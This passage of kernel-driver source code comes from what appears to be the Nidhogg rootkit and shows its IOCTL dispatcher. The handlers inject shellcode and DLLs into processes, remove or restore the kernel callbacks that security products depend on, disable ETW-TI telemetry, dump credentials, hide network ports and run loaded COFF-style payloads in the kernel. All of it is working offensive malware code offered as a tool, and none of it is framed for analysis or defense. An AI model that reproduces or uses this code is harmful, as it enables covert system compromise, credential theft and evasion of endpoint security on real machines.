			status = parameter2.CopyData(data->Parameter2, shellcodeInfo.Parameter2Size);

			if (!NT_SUCCESS(status))
				break;
			shellcodeInfo.Parameter2 = parameter2.Get();
		}

		if (shellcodeInfo.Parameter3Size > 0) {
			status = parameter3.CopyData(data->Parameter3, shellcodeInfo.Parameter3Size);

			if (!NT_SUCCESS(status))
				break;
			shellcodeInfo.Parameter3 = parameter3.Get();
		}

		switch (shellcodeInfo.Type) {
		case InjectionType::APCInjection: {
			if (!Features.ApcInjection) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, APC shellcode injection feature is unavaliable.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}

			status = NidhoggMemoryHandler->InjectShellcodeAPC(shellcodeInfo);
			break;
		}
		case InjectionType::CreateThreadInjection: {
			status = NidhoggMemoryHandler->InjectShellcodeThread(shellcodeInfo);
			break;
		}
		default:
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to inject shellcode (0x%08X)\n", status);
			break;
		}

		NidhoggLogger.Info(DRIVER_PREFIX "Shellcode injected successfully.\n");
		len += inputSize;
		break;
	}

	case IOCTL_INJECT_DLL:
	{
		IoctlDllInfo dllInfo{};
		
		if (inputSize != sizeof(IoctlDllInfo)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlDllInfo*>(buffer);
		dllInfo.Pid = data->Pid;
		dllInfo.Type = data->Type;
		SIZE_T dllPathSize = strnlen_s(data->DllPath, MAX_PATH_COPY);

		if (dllPathSize >= MAX_PATH_COPY) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		errno_t err = strcpy_s(dllInfo.DllPath, data->DllPath);

		if (err != 0) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}

		if (!IsValidPid(dllInfo.Pid)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		switch (dllInfo.Type) {
		case InjectionType::APCInjection: {
			if (!Features.ApcInjection) {
				NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, APC dll injection feature is unavaliable.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}

			status = NidhoggMemoryHandler->InjectDllAPC(dllInfo);
			break;
		}
		case InjectionType::CreateThreadInjection: {
			status = NidhoggMemoryHandler->InjectDllThread(dllInfo);
			break;
		}
		default:
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to inject DLL (0x%08X)\n", status);
			break;
		}

		NidhoggLogger.Info(DRIVER_PREFIX "DLL injected successfully.\n");
		len += inputSize;
		break;
	}

	case IOCTL_LIST_OBCALLBACKS:
	{
		if (inputSize != sizeof(IoctlCallbackList<ObCallback>)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlCallbackList<ObCallback>*>(buffer);

		if (data->Count == 0 && data->Callbacks) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		switch (data->Type) {
		case ObProcessType:
		case ObThreadType: {
			status = NidhoggAntiAnalysisHandler->ListObCallbacks(data, outputMode);
			break;
		}
		default:
			status = STATUS_INVALID_PARAMETER;
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list object callbacks (0x%08X).\n", status);
			break;
		}

		len += inputSize;
		break;
	}

	case IOCTL_LIST_PSROUTINES:
	{
		if (inputSize != sizeof(IoctlCallbackList<PsRoutine>)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlCallbackList<PsRoutine>*>(buffer);

		switch (data->Type) {
		case PsImageLoadType:
		case PsCreateProcessTypeEx:
		case PsCreateProcessType:
		case PsCreateThreadType:
		case PsCreateThreadTypeNonSystemThread: {
			status = NidhoggAntiAnalysisHandler->ListPsNotifyRoutines(data, outputMode);
			break;
		}
		default:
			status = STATUS_INVALID_PARAMETER;
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list ps routines (0x%08X).\n", status);
			break;
		}

		len += inputSize;
		break;
	}
	case IOCTL_LIST_REGCALLBACKS:
	{
		if (inputSize != sizeof(IoctlCallbackList<CmCallback>)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlCallbackList<CmCallback>*>(buffer);
		status = NidhoggAntiAnalysisHandler->ListRegistryCallbacks(data, outputMode);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list registry callbacks (0x%08X).\n", status);
			break;
		}

		len += inputSize;
		break;
	}

	case IOCTL_REMOVE_RESTORE_CALLBACK:
	{
		IoctlKernelCallback callbackInfo{};

		if (inputSize != sizeof(IoctlKernelCallback)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlKernelCallback*>(buffer);

		if (!IsValidKmMemory(data->CallbackAddress)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		callbackInfo.CallbackAddress = data->CallbackAddress;
		callbackInfo.Type = data->Type;
		callbackInfo.Remove = data->Remove;

		if (data->Remove) {
			switch (data->Type) {
			case PsImageLoadType:
			case PsCreateProcessType:
			case PsCreateProcessTypeEx:
			case PsCreateThreadType:
			case PsCreateThreadTypeNonSystemThread:
			case ObProcessType:
			case ObThreadType:
			case CmRegistryType: {
				status = NidhoggAntiAnalysisHandler->ReplaceCallback(callbackInfo);
				break;
			}
			default:
				status = STATUS_INVALID_PARAMETER;
			}
			NT_SUCCESS(status) ? NidhoggLogger.Info(DRIVER_PREFIX "Removed callback %p.\n", data->CallbackAddress) :
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to remove callback (0x%08X).\n", status);
		}
		else {
			switch (data->Type) {
			case PsImageLoadType:
			case PsCreateProcessType:
			case PsCreateProcessTypeEx:
			case PsCreateThreadType:
			case PsCreateThreadTypeNonSystemThread:
			case ObProcessType:
			case ObThreadType:
			case CmRegistryType: {
				status = NidhoggAntiAnalysisHandler->RestoreCallback(callbackInfo);
				break;
			}
			default:
				status = STATUS_INVALID_PARAMETER;
			}

			NT_SUCCESS(status) ? NidhoggLogger.Info(DRIVER_PREFIX "Restored callback %p.\n", data->CallbackAddress) :
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to restore callback (0x%08X).\n", status);
		}

		if (!NT_SUCCESS(status))
			break;
		len += inputSize;
		break;
	}

	case IOCTL_LIST_DISABLED_CALLBACKS:
	{
		const SIZE_T headerSize = FIELD_OFFSET(IoctlDisabledCallbackList, Callbacks);
		if (inputSize != 0 || outputSize < headerSize) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}

		auto data = static_cast<IoctlDisabledCallbackList*>(buffer);
		if (!data) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		const SIZE_T entriesCapacity = (outputSize - headerSize) / sizeof(IoctlDisabledCallbackEntry);
		status = NidhoggAntiAnalysisHandler->ListDisabledCallbacks(data, entriesCapacity, &len);
		break;
	}

	case IOCTL_ENABLE_DISABLE_ETWTI:
	{
		if (!Features.EtwTiTamper) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, ETW-TI tampering is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		if (inputSize != sizeof(bool)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<bool*>(buffer);
		status = NidhoggAntiAnalysisHandler->EnableDisableEtwTI(*data);

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to disable ETW-TI (0x%08X)\n", status);
			break;
		}

		len += inputSize;
		break;
	}

	case IOCTL_DUMP_CREDENTIALS:
	{
		if (outputSize == sizeof(IoctlCredentialsInfoSize)) {
			auto data = static_cast<IoctlCredentialsInfoSize*>(buffer);
			status = NidhoggMemoryHandler->DumpCredentials(data);
		}
		else if (outputSize == sizeof(IoctlCredentialsSize)) {
			if (inputSize != sizeof(IoctlCredentialsSizeRequest)) {
				status = STATUS_INVALID_PARAMETER;
				break;
			}
			auto data = static_cast<IoctlCredentialsSizeRequest*>(buffer);
			IoctlCredentialsSize* credentialsSize = data->Items;
			SIZE_T credentialsCapacity = data->Capacity;
			if (outputMode == KernelMode) {
				ULONG_PTR start = reinterpret_cast<ULONG_PTR>(buffer);
				ULONG_PTR address = reinterpret_cast<ULONG_PTR>(credentialsSize);
				if (address < start || address - start > capacity) {
					status = STATUS_INVALID_BUFFER_SIZE;
					break;
				}
				if (credentialsCapacity > (capacity - (address - start)) / sizeof(IoctlCredentialsSize)) {
					status = STATUS_INVALID_BUFFER_SIZE;
					break;
				}
			}
			status = NidhoggMemoryHandler->GetCredentialsSize(credentialsSize, outputMode,
				credentialsCapacity);

			if (NT_SUCCESS(status))
				NidhoggLogger.Info(DRIVER_PREFIX "Dumped credentials size successfully.\n");
		}
		else if (outputSize == sizeof(IoctlCredentialsInformation)) {
			auto data = static_cast<IoctlCredentialsInformation*>(buffer);
			status = NidhoggMemoryHandler->GetCredentials(data, outputMode);

			if (NT_SUCCESS(status))
				NidhoggLogger.Info(DRIVER_PREFIX "Dumped credentials successfully.\n");
		}
		else {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}

		if (!NT_SUCCESS(status)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to dump credentials (0x%08X)\n", status);
			break;
		}

		len += outputSize;
		break;
	}

	case IOCTL_HIDE_UNHIDE_PORT:
	{
		HiddenPort hiddenPort{};
		
		if (inputSize != sizeof(IoctlHiddenPort)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlHiddenPort*>(buffer);

		hiddenPort.Type = data->Type;
		hiddenPort.Remote = data->Remote;
		hiddenPort.Port = data->Port;

		if (hiddenPort.Port == 0 || (hiddenPort.Type != PortType::TCP && hiddenPort.Type != PortType::UDP)) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Buffer data is invalid.\n");
			status = STATUS_INVALID_PARAMETER;
			break;
		}

		if (data->Hide) {
			if (!NidhoggNetworkHandler->AddHiddenPort(hiddenPort)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to hide port.\n");
				status = STATUS_UNSUCCESSFUL;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Hid port %d.\n", hiddenPort.Port);
		}
		else {
			if (!NidhoggNetworkHandler->RemoveHiddenPort(hiddenPort)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to reveal port.\n");
				status = STATUS_NOT_FOUND;
				break;
			}
			NidhoggLogger.Info(DRIVER_PREFIX "Revealed port %d.\n", hiddenPort.Port);
		}

		len += inputSize;
		break;
	}
	case IOCTL_LIST_HIDDEN_PORTS:
	{
		if (outputSize != sizeof(IoctlHiddenPorts)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlHiddenPorts*>(buffer);

		if (!NidhoggNetworkHandler->ListHiddenPorts(data, outputMode)) {
			NidhoggLogger.Error(DRIVER_PREFIX "Failed to list hidden ports.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}

		len += outputSize;
		break;
	}
	case IOCTL_CLEAR_HIDDEN_PORTS:
	{
		if (inputSize != sizeof(PortType)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<PortType*>(buffer);
		NidhoggNetworkHandler->ClearHiddenPortsList(*data);
		break;
	}
	case IOCTL_EXEC_SCRIPT:
	{
#ifdef NIDHOGG_SCRIPT_ENABLED
		const ULONG requestHeader = FIELD_OFFSET(IoctlScriptRequest, Source);
		const ULONG responseHeader = FIELD_OFFSET(IoctlScriptResponse, Text);
		if (!buffer || inputSize < requestHeader ||
			outputSize < responseHeader + 1) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto request = static_cast<IoctlScriptRequest*>(buffer);
		if (request->Version != SCRIPT_ABI_VERSION || request->SourceLength == 0 ||
			request->SourceLength > SCRIPT_MAX_SOURCE_SIZE ||
			request->SourceLength != inputSize - requestHeader) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		if (KeGetCurrentIrql() != PASSIVE_LEVEL) {
			status = STATUS_NOT_SUPPORTED;
			break;
		}
		ULONG written = 0;
		status = ExecuteScript(deviceObject, request->Source, request->SourceLength,
			static_cast<IoctlScriptResponse*>(buffer),
			outputSize, &written);
		len = written;
#else
		status = STATUS_NOT_SUPPORTED;
#endif
		break;
	}
	case IOCTL_EXEC_NOF:
	{
		if (!Features.NofExecution) {
			NidhoggLogger.Warning(DRIVER_PREFIX "Due to previous error, NOF execution feature is unavaliable.\n");
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		if (inputSize != sizeof(IoctlCoff)) {
			status = STATUS_INVALID_BUFFER_SIZE;
			break;
		}
		auto data = static_cast<IoctlCoff*>(buffer);
		
		if (!data->EntryName || 
			data->DataSize == 0 ||
			!data->Data ||
			(data->ParameterSize > 0 && !data->Parameter)) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		IoctlCoff coff{};
		SIZE_T entryNameLen = strnlen_s(data->EntryName, MAX_PATH);

		if (entryNameLen == 0 || entryNameLen > MAX_PATH) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		errno_t err = strncpy_s(coff.EntryName, data->EntryName, entryNameLen);

		if (err != 0) {
			status = STATUS_INVALID_PARAMETER;
			break;
		}
		coff.DataSize = data->DataSize;
		MemoryAllocator<PVOID> dataBuffer(coff.DataSize);
		status = dataBuffer.CopyData(data->Data, coff.DataSize);

		if (!NT_SUCCESS(status))
			break;
		coff.Data = dataBuffer.Get();
		coff.ParameterSize = data->ParameterSize;
		MemoryAllocator<PVOID> parameterBuffer;

		if (coff.ParameterSize > 0) {
			if (!parameterBuffer.Alloc(coff.ParameterSize)) {
				status = STATUS_INSUFFICIENT_RESOURCES;
				break;
			}
			status = parameterBuffer.CopyData(data->Parameter, coff.ParameterSize);

			if (!NT_SUCCESS(status))
				break;
			coff.Parameter = parameterBuffer.Get();
		}
		__try {
			NofLoader loader = NofLoader(coff);
			status = loader.Load();

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to load NOF: (0x%08X)\n", status);
				break;
			}
			status = loader.Execute();

			if (!NT_SUCCESS(status)) {
				NidhoggLogger.Error(DRIVER_PREFIX "Failed to execute NOF: (0x%08X)\n", status);
				break;
			}
		}
		__except (EXCEPTION_EXECUTE_HANDLER) {
			NidhoggLogger.Error(DRIVER_PREFIX "Exception occurred while executing NOF: (0x%08X)\n", GetExceptionCode());
			status = STATUS_UNSUCCESSFUL;
			break;
		}
		break;
	}
	default:
		status = STATUS_INVALID_DEVICE_REQUEST;
		break;
	}

	// Restore the caller's IRQL when the shared dispatcher returns.
	if (KeGetCurrentIrql() != PASSIVE_LEVEL) {
		guard.SetExitIrql(guard.GetOriginalIrql());
		guard.SetIrql(PASSIVE_LEVEL, true);
	}

	*information = len;
	return status;
}


/*
* Description:
* NidhoggCreateClose is responsible for creating a success response for given IRP.
*
* Parameters:
* @DeviceObject [_Inout_ PDEVICE_OBJECT] -- Not used.
* @Irp			[_Inout_ PIRP]			 -- The IRP that contains the user data such as SystemBuffer, Irp stack, etc.
*
* Returns:
* @status		[NTSTATUS]			  -- Whether the function succeeded or not, if not the error code.
*/
_Function_class_(DRIVER_DISPATCH)
_IRQL_requires_max_(DISPATCH_LEVEL)
_IRQL_requires_same_
NTSTATUS NidhoggCreateClose(_Inout_ PDEVICE_OBJECT DeviceObject, _Inout_ PIRP Irp) {
	UNREFERENCED_PARAMETER(DeviceObject);
	Irp->IoStatus.Status = STATUS_SUCCESS;
	Irp->IoStatus.Information = 0;
	IoCompleteRequest(Irp, IO_NO_INCREMENT);
	return STATUS_SUCCESS;
}
